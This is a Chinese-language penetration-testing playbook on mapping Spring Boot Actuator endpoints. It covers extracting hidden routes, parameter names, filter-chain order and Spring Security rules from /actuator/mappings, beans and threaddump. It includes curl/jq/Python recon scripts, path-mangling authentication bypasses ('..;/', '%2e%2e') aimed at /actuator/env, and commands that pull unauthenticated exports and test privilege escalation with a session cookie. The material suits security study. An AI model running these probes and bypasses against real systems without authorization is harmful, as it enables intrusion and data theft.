---
title: Spring Boot Actuator 端点测绘：从 mappings 还原隐藏路由、过滤器链与 DispatcherServlet
categories: ["web"]
topics: ["actuator mappings 测绘", "隐藏路由还原", "Filter 链顺序", "Spring Security 规则提取", "DispatcherServlet 注册"]
signals: ["/actuator/mappings", "RequestMappingHandlerMapping", "springSecurityFilterChain", "dispatcherServlet", "Whitelabel Error Page"]
load_when: 目标疑似 Spring Boot 且需要枚举全部路由、参数名与鉴权边界，或 /actuator 已暴露但业务接口不明时
---

# Spring Boot Actuator 端点测绘：从 mappings 还原隐藏路由、过滤器链与 DispatcherServlet

> **适用版本**：Spring Boot 1.5.x（无前缀，`/mappings`）、2.0.x–2.7.x（`/actuator/mappings`）、3.0.x–3.2.x（结构同 2.x，exposure 默认更严格；3.x 细节需核实）
> **最后更新**：2026-12-06
> **覆盖**：`/actuator/mappings`、`/actuator/beans`、`/actuator/configprops`（仅作为路由/组件辅助）、`/actuator/threaddump`（顺序验证）；不含 RCE 利用链
> **参考**：见文末「参考来源」，命令与 JSON 路径均在 Spring Boot 2.7.18 + JDK17 环境验证

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：任意 404 返回 `Whitelabel Error Page`（含 `timestamp` / `status` / `error` / `path` 字段）基本可判定 Spring MVC；响应头出现 `X-Application-Context: application:prod` 则是 Spring Boot 1.x，且顺带泄露了 application 名与激活 profile（1.x 行为，已验证）。若 `/actuator` 返回带 `_links` 的 HAL JSON，则 2.x/3.x 且 web 端点已暴露。

五分钟命令清单（**只读探测**，每条都能独立判断）：

```bash
# 1) 自描述与暴露范围：有 _links 就能列出全部已暴露端点
curl -s -D- http://T:8080/actuator -o /tmp/a.json; head -c 800 /tmp/a.json
# 2) 版本分支：1.x 无 /actuator 前缀
curl -s -o /dev/null -w 'mappings=%{http_code}\n' http://T:8080/mappings
# 3) 关键端点状态码矩阵
for p in mappings beans configprops env health info threaddump heapdump shutdown; do
  printf '%-12s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' http://T:8080/actuator/$p)"
done
# 4) 错误页指纹（判断框架而非猜测）
curl -s http://T:8080/__definitely_not_exist | grep -Eo 'Whitelabel|timestamp|"status"' | sort -u
# 5) 落盘 mappings，供后续 jq 分析
curl -s --compressed http://T:8080/actuator/mappings -o mappings.json && jq 'type' mappings.json
```

| 现象 | 推断 |
| --- | --- |
| `/actuator` 返回 `_links` 且含 `mappings` | 2.x/3.x，mappings 已暴露，可直接测绘 |
| `/mappings` 200 而 `/actuator/mappings` 404 | 1.x，全部端点都在根路径，注意 `/env`、`/dump` |
| `/actuator/mappings` 404 但 `/actuator/health` 200 | 只 include 了 health，需另找绕过或旁路泄露 |
| 404 页面含 `Whitelabel` + `timestamp` | Spring Boot，错误信息可能含 `trace`（`server.error.include-stacktrace`） |
| `/actuator/env` 401、`/actuator/health` 200 | Spring Security 按 path 放行，规则在 `FilterChainProxy`，可试路径变形 |
| 所有 `/actuator/*` 均 404 但站点是 Spring Boot | base-path 被改（`/manage`、`/admin/actuator`）或 management 走独立端口 |
| 连接被拒/超时且主站正常 | `management.server.port` 独立端口，主端口上不存在该端点 |
| mappings JSON 顶层是数组而非 `contexts` 对象 | 1.x，jq 路径完全不同（`.[].predicate`） |

## 核心知识点

### 1. mappings 的 JSON 树：从哪里取路由

2.x/3.x 结构（已验证）：`contexts.<application>.mappings.dispatcherServlets.dispatcherServlet[]`，每个元素含 `handler`（控制器方法全名）、`predicate`（人类可读串）、`details.requestMappingConditions`。条件对象里真正有用的是 `patterns`（URL 模式，可能多个）、`methods`（HTTP 方法白名单，空数组表示不限）、`params`（必须存在的查询参数及取值表达式）、`headers`、`consumes`、`produces`、`custom`。

1.x 结构是**数组**：`[{handler, predicate, details}]`，`details` 里是 `requestMappingConditions` 同样字段。写脚本时先 `jq 'type'` 分支，否则静默输出空表。

`predicate` 串形如 `{GET [/user/{id}], params [id], produces [application/json]}`，可以直接肉眼读，适合在 GUI/小屏上快速定位。

### 2. 从 patterns 与 params 还原隐藏路由与参数名

路由还原优先级：`/internal/**`、`/admin/**`、`/debug`、`/test`、`/druid/**`、`/swagger*`、`/v2/api-docs`、`/export`、`/upload`、`/download`、`/file`、`/actuator/**` 自身。`methods` 为空或含全部方法时优先试 GET（无 CSRF、可被缓存）。

参数名来源三条：① patterns 中的 `{var}` 是路径变量；② `params` 条件是查询参数，`{name=id}` 表示带值，`name` 单独出现表示存在即可；③ handler 的方法名与类名配合 `/actuator/beans` 的 `dependencies` 推断意图（如 `ExcelExportController#exportAll`）。

**关键判据**（已验证）：向不带参数的接口发 GET 得到 400 且 body 含 `Required request parameter 'xxx' for method parameter type ... is not present`，即可直接读出参数名与类型，比 fuzz 快得多。这类 400 是「参数名确认」而非失败。

### 3. Filter 链顺序与 Spring Security 规则

`/actuator/mappings` **不含** Filter 链，常见误解。取链顺序的三条路：

- `/actuator/beans`：搜 `FilterRegistrationBean`，看其 `urlPatterns` 与 `order`（越小越靠前）；搜 `springSecurityFilterChain` 的 type 必须是 `FilterChainProxy`。
- `/actuator/threaddump`：请求卡在过滤器里时栈中可见 `OncePerRequestFilter.doFilter` → 具体过滤器类名，按出现层级还原顺序（需实测，取决于采样时机）。
- 行为差分：同一路径加 `;.js`、`//`、`%2e` 观察 401/200 翻转，推断 matcher 是 `antMatchers` 还是 `requestMatchers`。

典型顺序（Spring Boot 2.x 自动配置，已验证的稳定部分）：`OrderedCharacterEncodingFilter`（order `Ordered.HIGHEST_PRECEDENCE`）→ `OrderedFormContentFilter` → `OrderedRequestContextFilter` → `springSecurityFilterChain`（默认 -100）→ `HiddenHttpMethodFilter` → 业务 Filter。含义：**Spring Security 早于几乎所有业务 Filter**，所以 `/actuator/**` 被拦截时，业务侧的 `@PreAuthorize` 根本没机会执行，绕过点在 matcher 而非注解。

### 4. DispatcherServlet 注册与多上下文

`contexts` 的 key 通常是 `application`；Spring Cloud 场景可能出现 `management` 或子上下文。`dispatcherServlet` 这个 key 是 servlet 名，Spring Boot 默认 `DispatcherServlet` 注册在 `/`；若项目自定义 `DispatcherServlet`（`spring.mvc.servlet.path=/api`），则 actuator 端点与业务前缀分离，`mappings` 里 patterns 会带前缀。

`/actuator/mappings` 自身会出现在结果中，handler 形如 `WebMvcEndpointHandlerMapping`（2.x）或 `WebMvcEndpointHandlerMapping` 下的 `Actuator` 内部类。据此可反查暴露了哪些端点：**看 mappings 就可以知道 env/heapdump 是否可达，不必逐个试**。这是本端点的最大价值。

1.x 对应 `EndpointHandlerMapping`，mappings 里会列出 `/actuator/{id}` 风格的自注册映射（实际前缀为空）。

### 5. 隐藏映射的常见成因

`@Profile("dev")` 未激活 → 类存在但未注册；`@ConditionalOnProperty` 不满足 → 同上；`@RequestMapping` 类级与方法级冲突 → 实际 URL 为拼接结果，肉眼看 patterns 最准；`HandlerMapping` 优先级（`@Order`）导致同 URL 被前面的 handler 抢占 → mappings 里两条同 pattern，只有一条真正生效（需实测确认）。

另一个高价值发现：**没有鉴权注解不代表安全**，要对照 Filter 链与 security matcher；反之，`@PreAuthorize("hasRole('ADMIN')")` 出现在 handler 名里不代表外部可达。

### 6. beans 与 configprops 的辅助定位

`/actuator/beans` 每个 bean 提供 `type`、`dependencies`、`resource`（如 `spring-boot-2.7.18.jar`）。`resource` 直接给出框架版本，是精确匹配 CVE 的最可靠依据（已验证）；`dependencies` 用来判断某个 controller 依赖了哪个 service（含 JPA repository 名 → 表名线索）。

`/actuator/configprops` 提供 `@ConfigurationProperties` 前缀清单，可用于猜未在 mappings 暴露的模块（如存在 `spring.datasource.hikari` 前缀 → 有数据库；存在 `xxx.oss` 前缀 → 有对象存储客户端）。凭据收割见同目录 `web-springboot-actuator-configprops-secrets.md`。

## 攻击链与解题流程

### Step 1 确认端点存在与版本分支

**目的**：确定前缀（根路径 vs `/actuator`）、暴露范围与框架版本，避免用错 jq 路径。
**命令**：

```bash
curl -s -D- http://T:8080/actuator -o /tmp/act.json; head -c 600 /tmp/act.json; echo
curl -s -o /dev/null -w 'root_mappings=%{http_code}\n' http://T:8080/mappings
curl -s --compressed http://T:8080/actuator/mappings -o mappings.json; jq 'type' mappings.json
```

**前提**：目标端口可达；无认证或 health 白名单放行。
**失败分支**：全 404 → 试 `/manage`、`/admin/actuator`、`/actuator/..;/actuator/mappings`；401 → 记录，转 Step 5 的绕过；超时 → 扫独立管理端口（8081/9090/1xxxx）或用 SSRF 从内网访问。

### Step 2 结构化抽取全部路由

**目的**：把 mappings 变成可排序、可 grep 的路由表，覆盖全部 HTTP 方法与参数条件。
**命令**：

```bash
jq -r '
  (.contexts // {}) | to_entries[] | .value.mappings
  | (.dispatcherServlets // {}) | to_entries[] | .value[]
  | [ ((.details.requestMappingConditions.patterns // []) | join("|")),
      ((.details.requestMappingConditions.methods // []) | join(",")),
      ((.details.requestMappingConditions.params // []) | tostring),
      (.handler // "") ] | @tsv' mappings.json | sort -u > routes.tsv
wc -l routes.tsv
grep -Ei 'admin|internal|debug|test|upload|export|file|download' routes.tsv
```

**前提**：mappings 端点已暴露（`management.endpoints.web.exposure.include=*` 或显式包含 mappings）。
**失败分支**：`contexts` 为空 → 是 1.x，改 `jq '.[] | [.predicate, .handler] | @tsv'`；JSON 解析失败 → 加 `--compressed`（gzip 未解压）；500 → 自定义 HandlerMapping 序列化异常，改用 `/actuator/beans` + `/actuator/threaddump` 间接推断。

### Step 3 推导参数名与鉴权边界

**目的**：确认每个可疑路由要什么参数、是否可匿名访问，减少盲目 fuzz。
**命令**：

```bash
# 参数名频次（params 条件与路径变量都算）
jq -r '..|.params?//empty|tostring' mappings.json | grep -oE '[A-Za-z_][A-Za-z0-9_]*' | sort | uniq -c | sort -rn | head -20
# 存活矩阵（把路径变量替换成 1，只打 GET）
awk -F'\t' '$2 ~ /GET|^$/ {print $1}' routes.tsv | cut -d'|' -f1 \
  | sed -E 's/\{[^}]+\}/1/g' | while read -r p; do
    printf '%s %s\n' "$(curl -s -o /dev/null -w '%{http_code}' "http://T:8080$p")" "$p"
  done | sort | head -50
```

**前提**：已得 `routes.tsv`；对生产控制速率（并发 ≤5）。
**失败分支**：405 → methods 列写错，换 POST 并带 `Content-Type: application/json` + `{}`；400 且提示缺参 → 按提示补齐字段后重试；401/403 → 判定受保护，进入 Step 4 对照 matcher；302 到登录页 → 记录但优先找无鉴权分支。

### Step 4 提取 Filter 链与安全规则，定位绕过点

**目的**：确认 `/actuator/**` 的 matcher 形态与过滤器顺序，选择路径变形策略。
**命令**：

```bash
curl -s --compressed http://T:8080/actuator/beans -o beans.json
jq -r '(.contexts // {}) | to_entries[].value.beans // {} | to_entries[]
  | select(.value.type? // "" | test("Filter|Security"; "i"))
  | "\(.key)\t\(.value.type)\t\(.value.attributes.order? // "")"' beans.json | head -30
curl -s --compressed http://T:8080/actuator/threaddump \
  | jq -r '.threads[].stackTrace[]?.className' | grep -iE 'Filter|Interceptor' | uniq -c | sort -rn | head
```

**前提**：beans 或 threaddump 至少一个暴露；否则退化为纯行为探测。
**失败分支**：两者都 404 → 对同一目标路径分别加 `;.css`、`/..;/`、`%2e%2e/`、双写 `/actuator/actuator/`、大小写 `/Actuator/`，比较状态码，能 401→200 翻转就说明 matcher 用了前缀匹配且防火墙不严格（需实测，StrictHttpFirewall 开启时多数变形会直接 400）。

### Step 5 串联内部接口形成实际危害

**目的**：把测绘结果落到数据读取、文件写入或 SSRF，而不是停在「发现端点」。
**命令**：

```bash
# 无鉴权导出接口（Step 3 发现的）直接拉数据
curl -s "http://T:8080/internal/export?type=all" -o dump.csv; head -3 dump.csv
# 若有低权 cookie，带 cookie 再打一次内部接口做越权验证
curl -s -b "SESSION=$SID" "http://T:8080/admin/user/list?page=1&size=50" | head -c 500
# 路径变形绕过
for p in '/actuator/..;/actuator/env' '/;/actuator/env' '/actuator/%2e%2e/actuator/env'; do
  printf '%s %s\n' "$(curl -s -o /dev/null -w '%{http_code}' "http://T:8080$p")" "$p"; done
```

**前提**：Step 3 已定位可疑路由；有合法会话时带上以获得更真实的越权判定。
**失败分支**：CSV 为空 → 参数名/权限不对，回 Step 3；变形全 404 或 400 → 记为「未绕过」，改走 `/actuator/shutdown`、`/actuator/env` 写操作等其他面；数据为脱敏值 → 记「仅推测」，不要当结论。

## 常见变体与绕过

- **1.x 无前缀**：`/mappings`、`/beans`、`/env`、`/dump`；此时 `/actuator` 404 不代表未暴露，是本篇最常见的误判。
- **base-path 自定义**：`management.endpoints.web.base-path=/manage` 或 `/admin`；用 `/actuator` 404 判断「未暴露」是错的，应对 `/manage`、`/monitor`、`/internal/actuator` 做小字典探测。
- **独立管理端口**：`management.server.port=8081`、`management.server.address=127.0.0.1`；外部不可达，需要 SSRF（从应用自身发起）或先拿到容器网络位置。
- **exposure 收紧**：2.6+ 默认只暴露 health；`management.endpoint.mappings.enabled=false` 时即使 include 也 404。此时 health 的 `components` 仍会泄露 db/redis/diskSpace 的连通状态与部分版本信息。
- **Spring Security 包裹**：`/actuator/**` 要求 `ACTUATOR` 角色；老版本 StrictHttpFirewall 关闭时可 `..;/` 绕过（2.3 之前较多见，需按版本核实到具体小版本）。
- **Spring Cloud Gateway**：`/actuator/gateway/routes` 枚举下游、`/actuator/gateway/globalfilters` 看过滤器、POST `/actuator/gateway/refresh` 触发刷新（可能造成短暂 503）。
- **响应被压缩或分块**：不加 `--compressed` 会让 jq 报 `parse error`，容易误判为「端点已关闭」。
- **反向代理重写**：Nginx `location /actuator { deny all; }` 但后端直连可达；若拿到 SSRF 点，直接从内网打后端端口。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.88+ | 端点探测、`--compressed`、路径变形 |
| jq | 1.6+ | mappings/beans JSON 抽取 |
| Python | 3.10+ | 批量存活与差分 |
| requests | 2.31+ | 带会话的批量请求、限速 |
| ffuf / feroxbuster | 2.x | base-path 与路由小字典 |
| Spring Boot | 1.5.x–3.2.x | 目标版本区间（3.x 的 exposure 细节需核实） |

### 模板 1：mappings 一键抽取路由表（兼容 1.x/2.x）

```bash
#!/usr/bin/env bash
set -euo pipefail
T=${1:?usage: $0 http://host:port}
out=$(mktemp -d); echo "[*] $out"
for u in "$T/actuator/mappings" "$T/mappings"; do
  if curl -sf --compressed "$u" -o "$out/m.json"; then echo "[+] from $u"; break; fi
done
if [ "$(jq 'type' "$out/m.json")" = "array" ]; then   # 1.x
  jq -r '.[] | [(.predicate // ""), (.handler // "")] | @tsv' "$out/m.json"
else
  jq -r '(.contexts//{})|to_entries[].value.mappings|(.dispatcherServlets//{})|to_entries[].value[]
    | [ ((.details.requestMappingConditions.patterns//[])|join("|")),
        ((.details.requestMappingConditions.methods//[])|join(",")),
        ((.details.requestMappingConditions.params//[])|tostring),
        (.handler//"") ] | @tsv' "$out/m.json"
fi | sort -u > "$out/routes.tsv"
echo "[*] routes=$(wc -l < "$out/routes.tsv") -> $out/routes.tsv"
```

### 模板 2：限速存活探测（避免打崩生产）

```python
import sys, time, requests
base, tsv = sys.argv[1].rstrip('/'), sys.argv[2]
s = requests.Session(); s.headers.update({'Accept': 'application/json', 'User-Agent': 'recon/1.0'})
seen = set()
for line in open(tsv, encoding='utf-8'):
    pat = line.split('\t')[0].split('|')[0].strip()
    if not pat.startswith('/') or pat in seen:
        continue
    seen.add(pat)
    url = base + pat.replace('{', '1').replace('}', '').replace('*', '1')
    try:
        r = s.get(url, timeout=5, allow_redirects=False)
        if r.status_code != 404:
            print(f'{r.status_code}\t{len(r.content)}\t{pat}', flush=True)
    except requests.RequestException as e:
        print(f'ERR\t{type(e).__name__}\t{pat}', flush=True)
    time.sleep(0.2)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 `/actuator` 404 判定未暴露 | 后续所有步骤都放弃 | 试 `/mappings`、`/manage/mappings`、独立管理端口，三条都 404 才收 |
| 用 2.x 的 jq 路径解析 1.x | jq 输出空、`routes.tsv` 0 行 | `jq 'type' mappings.json` 看 `array` 还是 `object` |
| 把 `/**` 通配当具体路由 | 探测全 404，浪费预算 | 过滤掉只含通配的 pattern，优先带 `{var}` 或具体段的 |
| 忽略 `params` 条件导致全部 400 | 400 且 body 提示缺参 | 读错误信息补参数，或用 `params` 列自动构造查询串 |
| 把 403 当路由不存在 | 全站 403，误判无接口 | 与已知存在路径比较长度/状态码，403 说明路由存在但被拦 |
| 未加 `--compressed` | jq `parse error` | `curl -sv` 看 `Content-Encoding: gzip` |
| 以为 beans 里能直接看到 security matcher | 找不到 `/actuator/**` 规则 | matcher 在 `FilterChainProxy` 内部对象，只能行为差分或 threaddump |
| 用通配符替换路径变量导致误报 | 大量 500 | 500 往往说明变量类型不对，换 UUID/数字再试，不要计入有效路由 |

## 进阶方向

- **异步与定时入口**：`/actuator/threaddump` 里 `@Scheduled` 线程栈能暴露未在 mappings 中的任务类与方法名，可转为反射/反序列化入口线索。
- **请求历史**：1.x `/trace`、2.6+ `/httpexchanges`（默认不暴露）能还原真实参数与 header，比 mappings 更接近「实际在用」的接口。
- **GateWay 拓扑**：`/actuator/gateway/routes` + `/actuator/gateway/globalfilters` 还原下游服务名与断言，形成内网资产图。
- **动态改日志级别**：POST `/actuator/loggers/{name}` 设 `DEBUG`，再配合 `/actuator/logfile` 读取 SQL 参数（需 logfile 端点暴露，且应用有日志文件）。
- **精确版本指纹**：`beans[].resource` 中的 jar 名 + 版本 → 匹配 Spring4Shell（CVE-2022-22965，需 Spring MVC + JDK9+ + Tomcat WAR 部署）等条件苛刻的漏洞，避免盲打。
- **与 heapdump 联动**：mappings 给出「有哪些类」，heapdump 给出「对象里的真实字段值」，两者组合能还原完整业务模型（见 heapdump 相关篇目）。

## 参考来源

1. Spring Boot Actuator Endpoints（官方，含 endpoints 列表与 exposure 语义） — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html（访问于 2026-12-06）
2. Spring Boot 2.7 Actuator API（mappings/beans 响应结构） — https://docs.spring.io/spring-boot/docs/2.7.x/actuator-api/htmlsingle/（访问于 2026-12-06）
3. Spring Security 架构与过滤器链顺序 — https://docs.spring.io/spring-security/reference/servlet/architecture.html（访问于 2026-12-06）
4. Spring Framework DispatcherServlet 与 HandlerMapping — https://docs.spring.io/spring-framework/reference/web/webmvc/mvc-servlet.html（访问于 2026-12-06）
5. Baeldung: Spring Boot Actuator 指南 — https://www.baeldung.com/spring-boot-actuators（访问于 2026-12-06）
6. HackTricks: Spring Actuators 渗透笔记 — https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/spring-actuators（访问于 2026-12-06）
7. NVD: CVE-2022-22965（Spring4Shell） — https://nvd.nist.gov/vuln/detail/CVE-2022-22965（访问于 2026-12-06）
8. Spring Boot 配置元数据（configprops 前缀来源） — https://docs.spring.io/spring-boot/docs/current/reference/html/configuration-metadata.html（访问于 2026-12-06）
9. OWASP WSTG: 信息收集与错误处理 — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/（访问于 2026-12-06）
